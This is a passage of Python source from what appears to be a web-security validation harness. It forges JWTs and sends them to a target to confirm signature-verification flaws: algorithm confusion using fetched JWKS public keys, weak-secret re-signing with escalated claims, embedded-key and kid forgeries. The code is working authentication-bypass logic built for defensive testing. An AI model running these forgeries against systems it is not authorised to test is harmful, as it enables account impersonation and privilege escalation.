            ("payload-tamper (original signature reused)", _forge_keep_sig(header, payload, case.sig))])
        if case.weak_key is not None:
            # Elevated claims first; the captured claims with one added keep the
            # identity, for a server that looks the elevated name up and finds nobody.
            plan.forgeries = [(WEAK_SECRET, jwt_weak_secret.sign(header, claims, case.weak_key))
                              for claims in (_escalate(payload), {**payload, "harness_probe": "resigned"})
                              ] + plan.forgeries
        # RS256 -> HS256 algorithm confusion.  Fetch only standard same-origin
        # JWKS endpoints and treat the exposed RSA public key bytes as the HMAC
        # secret.  A robust verifier rejects this because it pins the algorithm
        # and key type; a confused verifier validates our attacker-signed token.
        # Public keys the run already captured anywhere in scope (a PEM or a JWK
        # in any answer) are used the same way, without fetching anything.
        if str(header.get("alg") or "").upper().startswith("RS"):
            jwks_seen: set[str] = set()
            await self._jwt_jwks_forgeries(case, plan, jwks_seen)
            self._jwt_captured_key_forgeries(case, plan, jwks_seen)
        plan.forgeries += _embedded_jwk_forgeries(header, payload)
        plan.forgeries += _kid_forgeries(header, payload)
        return plan

    async def _jwt_jwks_forgeries(self, case: _JwtCase, plan: _ForgeryPlan, jwks_seen: set[str]) -> None:
        """HS256 forgeries signed with each RSA key the same-origin JWKS endpoints publish."""
        exchange, header = case.exchange, case.header
        origin = f"{urlsplit(exchange.url).scheme}://{urlsplit(exchange.url).netloc}"
        for path in ("/jwks.json", "/.well-known/jwks.json"):
            plan.jwks_probes += 1
            key_status, key_body = await self._jwt_send(case, origin + path, {})
            if key_status is None:
                plan.misses.append(f"GET {path}: {key_body or 'no response'}")
                continue
            if key_status >= 400:
                continue
            for key_kid, pem in _rsa_jwks_to_pem(key_body, str(header.get("kid") or "") or None):
                fingerprint = hashlib.sha256(pem).hexdigest()
                if fingerprint in jwks_seen:
                    continue
                jwks_seen.add(fingerprint)
                confused_header = dict(header)
                confused_header["alg"] = "HS256"
                if key_kid:
                    confused_header["kid"] = key_kid
                plan.forgeries.append(("RS256 public-key/HMAC algorithm confusion",
                                       _hs256(confused_header, case.payload, pem)))

    def _jwt_captured_key_forgeries(self, case: _JwtCase, plan: _ForgeryPlan, jwks_seen: set[str]) -> None:
        """HS256 forgeries signed with public keys the run already captured in scope, capped."""
        header = case.header
        header_kid = str(header.get("kid") or "") or None
        for key_kid, secret in _captured_key_secrets(self._captured_public_keys(case.exchange),
                                                     header_kid):
            if plan.captured_key_forgeries >= _MAX_CAPTURED_KEY_FORGERIES:
                break
            fingerprint = hashlib.sha256(secret).hexdigest()
            if fingerprint in jwks_seen:
                continue
            jwks_seen.add(fingerprint)
            confused_header = dict(header)
            confused_header["alg"] = "HS256"
            if key_kid:
                confused_header["kid"] = key_kid
            plan.captured_key_forgeries += 1
            plan.forgeries.append(("RS256 public-key/HMAC algorithm confusion (a public key "
                                   "the run captured)", _hs256(confused_header, case.payload, secret)))

    async def _jwt_step_verdict(self, case: _JwtCase, plan: _ForgeryPlan) -> ValidationResult:
        """Send each forgery: the first one accepted confirms; else inconclusive or not_confirmed."""
        exchange = case.exchange
        g_status = case.g_sent[0]
        unlike = ""
        for label, forged in plan.forgeries:
            f_sent = await self._jwt_send(case, exchange.url, case.headers_with(forged))
            f_status, f_body = f_sent
            if f_status is None or throttled(f_status):
                plan.misses.append(f"{label}: {throttled(f_status) or f_body or 'no response'}")
                continue
            if token_accepted(f_status, f_body) and not (granted := await self._jwt_forged_granted(case, f_sent)):
                if granted is None:
                    unlike = unlike or label
                continue
            if token_accepted(f_status, f_body):
                result = (await self._jwt_weak_secret_confirmed(case, f_sent) if label == WEAK_SECRET else
                          await self._jwt_forgery_confirmed(case, label, f_sent))
                return await self._jwt_settled(
                    case, result, case.headers_with(forged), case.headers_with(self._garbage(case)),
                    lambda sent: self._jwt_forged_granted(case, sent))
        if unlike and not plan.misses:
            return self._jwt_counted(case, ValidationResult(
                self.name, "not_confirmed", "jwt", confidence=0.4, control_outcome="inconclusive",
                summary=f"OBSERVATION (not confirmed): a forged token ({unlike}) and a garbage-signature token "
                        f"both got HTTP 200 answers that differ from each other, but the forged one's is not "
                        f"what the captured token gets, so it may be another refusal.",
                evidence=f"This application answers refused tokens with HTTP {g_status} at {exchange.url}.",
                manual_verification="Read the forged token's answer: content only a signed-in account may see "
                                    "means the signature is not verified."))
        return self._jwt_unconfirmed(case, plan)

    async def _jwt_forgery_confirmed(self, case: _JwtCase, label: str, f_sent) -> ValidationResult:
        """A forged token was accepted where garbage was refused."""
        f_status, f_body = f_sent
        kidnote = " (kid key-confusion)" if "kid" in label else ""
        return ValidationResult(
            self.name, "confirmed", "jwt", confidence=0.9,
            summary=f"JWT signature not verified: a forged token ({label}) was accepted where a "
                    f"garbage-signature token was rejected -- authentication bypass / privilege "
                    f"escalation{kidnote}.",
            evidence=(f"garbage token -> HTTP {case.g_sent[0]} (rejected); forged {label} with changed claims -> "
                      f"HTTP {f_status} (accepted) at {case.exchange.url}. The verifier honours the forged token."),
            raw_output=(f_body or "")[:600]).with_artifacts(
                baseline=await self._jwt_baseline(case), attack=f_sent, controls=[case.g_sent])

    async def _jwt_forged_granted(self, case: _JwtCase, f_sent) -> bool | None:
        """Whether a forged token's 2xx answer is access. True: it shows what the
        captured token gets, or this application refuses a bad token by status and
        this answer is no refusal. False: it is the garbage token's (or the missing
        token's) own answer. None: neither, where refusals are 200s too."""
        g_sent = case.g_sent
        r_sent = await self._jwt_replay(case)
        refused = self.refusals_of(case, r_sent)
        if r_sent[0] is not None and access_shown(f_sent, r_sent, refused):
            return True
        masked = (f_sent[0], mask_volatile(f_sent[1]))
        if any(_answers_materially_same(masked, (s[0], mask_volatile(s[1]))) for s in refused) \
                or refusal(f_sent[0], f_sent[1], r_sent[1] if r_sent[0] is not None else None):
            return False
        return True if not 200 <= g_sent[0] < 300 else None

    @staticmethod
    def accepts(answer) -> bool:
        return token_accepted(*answer)

    @staticmethod
    def refusals_of(case: _JwtCase, r_sent) -> list:
        """The answers of this case that are refusals: the garbage token's, and the missing
        token's unless it is a public view that the token does not change."""
        n_sent = case.n_sent
        public = n_sent[0] is None or (token_accepted(*n_sent) and (
            r_sent[0] is None or _answers_materially_same(n_sent, r_sent)))
        return [case.g_sent] if public else [case.g_sent, n_sent]

    async def _jwt_weak_secret_confirmed(self, case: _JwtCase, f_sent) -> ValidationResult:
        """A token re-signed with the recovered key was accepted where garbage was refused."""
        f_status, f_body = f_sent
        return ValidationResult(
            self.name, "confirmed", "jwt", confidence=0.95,
            summary="JWT signed with a guessable HMAC secret: the key was recovered "
                    "offline from a short wordlist and a token re-signed with it, with "
                    "changed claims, was accepted -- any identity can be forged.",
            evidence=(f"{case.header.get('alg')} key recovered offline ({len(case.weak_key or b'')} "
                      f"bytes, value withheld); garbage-signature token -> HTTP {case.g_sent[0]} "
                      f"(rejected), re-signed token -> HTTP {f_status} (accepted) at "
                      f"{case.exchange.url}."),
            raw_output=(f_body or "")[:600]).with_artifacts(
                baseline=await self._jwt_baseline(case), attack=f_sent, controls=[case.g_sent])

    def _jwt_unconfirmed(self, case: _JwtCase, plan: _ForgeryPlan) -> ValidationResult:
        """No forgery accepted: inconclusive when a probe went unanswered, else not_confirmed."""
        exchange, g_status = case.exchange, case.g_sent[0]
        forgeries, misses = plan.forgeries, plan.misses
        if misses:
            total = len(forgeries) + plan.jwks_probes
            return self._jwt_counted(case, ValidationResult(
                self.name, "inconclusive", "jwt", confidence=0.0,
                summary=f"JWT forgery check incomplete: {len(misses)} of {total} probe(s) got no "
                        f"response ({'; '.join(misses[:3])}); not a negative result",
                evidence=f"garbage -> HTTP {g_status}; {total - len(misses)} answered probe(s) were "
                         f"rejected at {exchange.url}, but a forgery that never answered was not "
                         f"rejected."))
        # The control HELD only when the captured token's own replay was seen
        # accepted (r_sent, the positive reference) while the garbage control and
        # every forgery were rejected. Without that replay a rejection could be the
        # route rejecting every token (an expired capture), so it is not a held
        # control and the gate reports the finding unverified, not refuted.
        r_sent = case.r_sent
        replay_accepted = (r_sent is not None and r_sent[0] is not None
                           and token_accepted(*r_sent)
                           and not _answers_materially_same(r_sent, case.g_sent))
        captured_key_forgeries = plan.captured_key_forgeries
        return self._jwt_counted(case, ValidationResult(
            self.name, "not_confirmed", "jwt", confidence=0.6,
            control_outcome=CONTROL_HELD if replay_accepted else "",
            summary="JWT signature appears to be verified: alg:none, reused-signature, embedded-key and kid "
                    "key-confusion forgeries were all rejected like the garbage control.",
            evidence=f"garbage -> HTTP {g_status}; all {len(forgeries)} forgeries rejected at {exchange.url}."
                     + (f" They include {captured_key_forgeries} RS256/HS256 key-confusion "
                        f"forgeries signed with public keys the run captured."
                        if captured_key_forgeries else "")))
